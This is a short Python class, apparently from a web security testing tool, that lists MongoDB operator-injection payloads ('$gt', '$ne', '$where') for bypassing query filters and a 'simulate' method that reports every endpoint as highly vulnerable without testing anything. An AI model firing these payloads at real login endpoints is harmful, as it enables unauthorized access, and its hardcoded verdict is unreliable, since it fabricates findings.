from utils.logger import log_info, log_error, log_warning

class NoSQLInjector:
    def __init__(self, target_url):
        self.target_url = target_url

    def get_mongo_payloads(self):
        return [
            '{"$gt": ""}',
            '{"$ne": null}',
            '{"$where": "this.password.length > 0"}'
        ]

    def simulate_injection(self, endpoint, param):
        log_info(f"Simulating NoSQL injection on {endpoint} param: {param}")
        return {
            "endpoint": endpoint,
            "param": param,
            "payload": '{"$ne": null}',
            "vulnerable": True,
            "severity": "High"
        }
